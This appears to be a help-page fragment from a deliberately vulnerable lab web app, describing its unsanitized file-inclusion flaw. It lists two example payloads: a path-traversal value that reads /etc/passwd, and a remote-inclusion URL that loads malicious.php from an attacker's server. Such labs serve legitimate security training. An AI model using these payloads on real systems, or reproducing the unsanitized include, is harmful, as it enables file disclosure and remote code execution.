<div>
  <h3>Help (Vulnerable)</h3>
  <p>This is the <strong>vulnerable</strong> instance. Try parameter-based file inclusion:</p>
  <ul>
    <li><code>?page=../../../../etc/passwd</code> (LFI example)</li>
    <li><code>?page=http://&lt;your-vm-ip>:8000/malicious.php</code> (RFI example - requires attacker server)</li>
  </ul>
  <p><em>Note:</em> This application intentionally includes files from the page parameter without sanitization.</p>
</div>
